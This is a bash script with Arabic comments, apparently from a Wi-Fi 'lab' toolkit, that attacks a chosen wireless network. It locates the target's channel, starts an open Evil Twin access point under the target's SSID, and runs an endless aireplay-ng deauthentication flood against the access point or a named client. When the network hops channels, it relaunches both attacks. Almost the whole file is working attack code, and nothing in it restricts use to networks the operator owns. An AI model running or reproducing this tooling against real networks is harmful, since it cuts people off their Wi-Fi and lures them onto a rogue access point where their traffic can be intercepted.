#!/usr/bin/env bash
set -euo pipefail

if [[ "${EUID}" -ne 0 ]]; then
  echo "[!] شغّل السكريبت بصلاحيات root." >&2
  exit 1
fi

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
LAB_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
CONFIG_FILE="${LAB_ROOT}/config.env"

# 1. تحميل الإعدادات من lab/config.env
if [[ -f "${CONFIG_FILE}" ]]; then
  set -a
  # shellcheck disable=SC1090
  . "${CONFIG_FILE}"
  set +a
fi

IFACE="${MON_IFACE:-${LAB_IFACE:-wlan1}}"
BSSID="${TARGET_BSSID:-}"
SSID="${TARGET_SSID:-}"
CHAN="${TARGET_CHANNEL:-}"
CLIENT="${TARGET_CLIENT:-}"
OUT_FILE="${LAB_ROOT}/outputs/wifi/demo_frames.jsonl"

mkdir -p "$(dirname "${OUT_FILE}")"

# 2. تفعيل وضع المراقبة (Monitor Mode) على الكارت أولاً لنتمكن من فحص القناة
MON_IFACE_ACTIVE="${IFACE}"
ip link set "${IFACE}" down 2>/dev/null || true
if iw dev "${IFACE}" set type monitor 2>/dev/null; then
  MON_IFACE_ACTIVE="${IFACE}"
elif command -v airmon-ng >/dev/null 2>&1; then
  airmon-ng start "${IFACE}" >/dev/null 2>&1 || true
  if ip link show "${IFACE}mon" >/dev/null 2>&1; then
    MON_IFACE_ACTIVE="${IFACE}mon"
  fi
fi
ip link set "${MON_IFACE_ACTIVE}" up 2>/dev/null || true

# 3. إذا كانت القناة مجهولة أو N/A، استخرجها حياً من الهواء عبر airodump-ng أو استخدم القناة الافتراضية 6
if [[ -z "${CHAN}" ]] || [[ "${CHAN}" == "N/A" ]] || ! [[ "${CHAN}" =~ ^[0-9]+$ ]]; then
  echo "[*] القناة غير محددة (${CHAN:-empty})، جاري اكتشافها من الهواء للهدف..."
  CHAN=""

  if [[ -n "${BSSID}" ]] && command -v airodump-ng >/dev/null 2>&1; then
    tmp_ch="/tmp/a2s_chan_$$"
    rm -f "${tmp_ch}"*
    timeout 3 airodump-ng --band bg --output-format csv -w "${tmp_ch}" "${MON_IFACE_ACTIVE}" >/dev/null 2>&1 || true
    if [[ -f "${tmp_ch}-01.csv" ]]; then
      found_chan="$(awk -F',' -v tgt="${BSSID}" 'tolower($1) ~ tolower(tgt) {gsub(/ /, "", $4); if ($4 ~ /^[0-9]+$/) {print $4; exit}}' "${tmp_ch}-01.csv" || true)"
      if [[ -n "${found_chan}" ]]; then
        CHAN="${found_chan}"
        echo "[✓] تم العثور على القناة الحقيقية للشبكة: Channel ${CHAN}"
      fi
    fi
    rm -f "${tmp_ch}"*
  fi

  if [[ -z "${CHAN}" ]] || ! [[ "${CHAN}" =~ ^[0-9]+$ ]]; then
    CHAN="6"
    echo "[!] تعذر قراءة القناة من المسح السريع، سيتم استخدام القناة الافتراضية Channel ${CHAN}."
  fi
fi

# 4. التأكد الحاسم من وجود BSSID وقناة حقيقية
if [[ -z "${BSSID}" ]]; then
  echo "[ERROR] لم يتم العثور على TARGET_BSSID. حدد الهدف عبر wifi_select.sh أولاً." >&2
  exit 1
fi

if [[ -z "${CHAN}" ]] || [[ "${CHAN}" == "N/A" ]]; then
  echo "[ERROR] تعذر تحديد القناة اللاسلكية للشبكة المستهدفة تلقائياً من الهواء." >&2
  exit 1
fi

echo "[✓] تم قفل الهدف: BSSID=${BSSID} على القناة الفعلية Channel ${CHAN}"

# 5. تثبيت كارت الشبكة على القناة الحقيقية المكتشفة
echo "[*] ضبط كارت المراقبة ${MON_IFACE_ACTIVE} على القناة ${CHAN} (HT20)..."
iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" HT20 2>/dev/null || \
  iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" 2>/dev/null || \
  iwconfig "${MON_IFACE_ACTIVE}" channel "${CHAN}" 2>/dev/null || true

DEAUTH_PID=""
CAP_PID=""
AP_PID=""

cleanup() {
  echo ""
  echo "[*] إيقاف التشغيل وتنظيف العمليات..."
  for pid in "${DEAUTH_PID}" "${CAP_PID}" "${AP_PID}"; do
    if [[ -n "${pid}" ]] && kill -0 "${pid}" 2>/dev/null; then
      kill -TERM "${pid}" 2>/dev/null || true
      wait "${pid}" 2>/dev/null || true
    fi
  done
  pkill -f "evil_twin_dhcp.sh" 2>/dev/null || true
  pkill -f "aireplay-ng" 2>/dev/null || true
  if ip link show mon0 >/dev/null 2>&1; then
    iw dev mon0 del 2>/dev/null || true
  fi
  if [[ -d "/sys/class/net/${IFACE}" ]]; then
    ip link set "${IFACE}" down 2>/dev/null || true
    iw dev "${IFACE}" set type managed 2>/dev/null || true
    ip link set "${IFACE}" up 2>/dev/null || true
  fi
  echo "[+] تم الإيقاف بنجاح."
  exit 0
}
trap cleanup INT TERM EXIT

# 6. دالة تشغيل/إعادة تشغيل نقطة الوصول Evil Twin على القناة الحالية
LOGS_DIR="${LAB_ROOT}/outputs/logs"
mkdir -p "${LOGS_DIR}"
AP_SCRIPT="${LAB_ROOT}/02-evil-twin-mitm/evil_twin_dhcp.sh"

start_evil_twin() {
  if [[ -n "${AP_PID}" ]] && kill -0 "${AP_PID}" 2>/dev/null; then
    kill -TERM "${AP_PID}" 2>/dev/null || true
    wait "${AP_PID}" 2>/dev/null || true
  fi
  if [[ -f "${AP_SCRIPT}" ]]; then
    echo "[*] إطلاق نقطة وصول Evil Twin المفتوحة باسم '${SSID:-${BSSID}}' على القناة ${CHAN}..."
    TARGET_CHANNEL="${CHAN}" bash "${AP_SCRIPT}" >> "${LOGS_DIR}/evil_twin_dhcp.log" 2>&1 &
    AP_PID=$!
    sleep 2
  fi
}

start_evil_twin

# 7. إنشاء واجهة مراقبة افتراضية mon0 بعد استقرار hostapd حتى لا يتعارضا على كارت واحد
if command -v iw >/dev/null 2>&1 && [[ -d "/sys/class/net/${IFACE}" ]]; then
  if ! ip link show mon0 >/dev/null 2>&1; then
    if iw dev "${IFACE}" interface add mon0 type monitor 2>/dev/null; then
      ip link set mon0 up 2>/dev/null || true
      iw dev mon0 set channel "${CHAN}" 2>/dev/null || true
      MON_IFACE_ACTIVE="mon0"
      echo "[*] تم إنشاء واجهة مراقبة افتراضية mon0 على القناة ${CHAN} بالتزامن مع hostapd."
    fi
  else
    ip link set mon0 up 2>/dev/null || true
    MON_IFACE_ACTIVE="mon0"
  fi
fi

# 7. تسجيل قياسات الإطارات حياً
(
  while true; do
    ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
    cur_ch="$(iw dev "${MON_IFACE_ACTIVE}" info 2>/dev/null | awk '/channel/{print $2}' || echo "${CHAN}")"
    printf '{"ts":"%s","iface":"%s","channel":"%s","bssid":"%s","client":"%s","status":"running"}\n' \
      "${ts}" "${MON_IFACE_ACTIVE}" "${cur_ch}" "${BSSID}" "${CLIENT}" >> "${OUT_FILE}"
    sleep 1
  done
) &
CAP_PID=$!

# 8. دالة تشغيل/إعادة تشغيل هجوم Deauth على القناة الحالية
start_deauth() {
  if [[ -n "${DEAUTH_PID}" ]] && kill -0 "${DEAUTH_PID}" 2>/dev/null; then
    kill -TERM "${DEAUTH_PID}" 2>/dev/null || true
    wait "${DEAUTH_PID}" 2>/dev/null || true
  fi
  if command -v aireplay-ng >/dev/null 2>&1; then
    if [[ -n "${CLIENT}" ]]; then
      aireplay-ng --ignore-negative-one --deauth 0 -a "${BSSID}" -c "${CLIENT}" "${MON_IFACE_ACTIVE}" >> "${LOGS_DIR}/aireplay.log" 2>&1 &
    else
      aireplay-ng --ignore-negative-one --deauth 0 -a "${BSSID}" "${MON_IFACE_ACTIVE}" >> "${LOGS_DIR}/aireplay.log" 2>&1 &
    fi
    DEAUTH_PID=$!
  else
    echo "[!] aireplay-ng غير مثبت؛ يعمل السكريبت في وضع الرصد والمتابعة فقط." >&2
  fi
}

start_deauth

# 9. متابعة سريعة لتغيّر قناة الشبكة تلقائياً (فقط عندما لا يكون hostapd مقفلاً على نفس الـ PHY)
# ملاحظة فيزيائية: على كارت واحد، hostapd يقفل الـ PHY على قناته — فواجهة mon0 لا تستطيع
# مسح القنوات الأخرى لاكتشاف نطّ الهدف. التتبّع التلقائي يعمل فقط في النافذة قبل تشغيل الـ AP.
DEGRADE_NOTED=0
while true; do
  sleep 6
  if pgrep -f "hostapd " >/dev/null 2>&1; then
    # الـ AP يملك الكارت: نبقى مقفولين على قناته بدل تتبّع وهمي لا يعمل على راديو واحد.
    if [[ "${DEGRADE_NOTED}" -eq 0 ]]; then
      ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
      printf '{"module":"wifi_demo","event":"channel_follow_degraded","timestamp":"%s","bssid":"%s","channel":"%s","summary":"Single-radio AP holds the PHY on Channel %s; automatic channel-follow is disabled (physics). Lock the demo to a fixed channel or add a second monitor NIC to track hops."}\n' \
        "${ts}" "${BSSID}" "${CHAN}" "${CHAN}" >> "${OUT_FILE}"
      DEGRADE_NOTED=1
    fi
    sleep 24
    continue
  fi
  DEGRADE_NOTED=0
  if command -v airodump-ng >/dev/null 2>&1; then
    tmp_track="/tmp/a2s_track_$$"
    rm -f "${tmp_track}"*
    timeout 2 airodump-ng --band bg --output-format csv -w "${tmp_track}" "${MON_IFACE_ACTIVE}" >/dev/null 2>&1 || true
    if [[ -f "${tmp_track}-01.csv" ]]; then
      live_ch="$(awk -F',' -v tgt="${BSSID}" 'tolower($1) ~ tolower(tgt) {gsub(/ /, "", $4); if ($4 ~ /^[0-9]+$/) {print $4; exit}}' "${tmp_track}-01.csv" || true)"
      if [[ -n "${live_ch}" ]] && [[ "${live_ch}" != "${CHAN}" ]]; then
        echo "[⚡] تم رصد تغيير قناة الشبكة الهدف: ${CHAN} -> ${live_ch}. جاري التحديث والتشغيل تلقائياً..."
        CHAN="${live_ch}"
        if command -v python3 >/dev/null 2>&1; then
          python3 -c '
import sys, os
sys.path.insert(0, sys.argv[1])
from core.config_store import ConfigStore
ConfigStore(sys.argv[1]).update_config({"TARGET_CHANNEL": sys.argv[2]})
' "${LAB_ROOT}" "${CHAN}" 2>/dev/null || true
        fi
        start_evil_twin
        iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" HT20 2>/dev/null || \
          iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" 2>/dev/null || true
        start_deauth
        ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
        printf '{"module":"wifi_demo","event":"channel_hopped","timestamp":"%s","bssid":"%s","channel":"%s","summary":"Target hopped to Channel %s — Evil Twin & Deauth auto-restarted!"}\n' \
          "${ts}" "${BSSID}" "${CHAN}" "${CHAN}" >> "${OUT_FILE}"
      else
        iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" HT20 2>/dev/null || \
          iw dev "${MON_IFACE_ACTIVE}" set channel "${CHAN}" 2>/dev/null || true
      fi
    fi
    rm -f "${tmp_track}"*
  fi
done
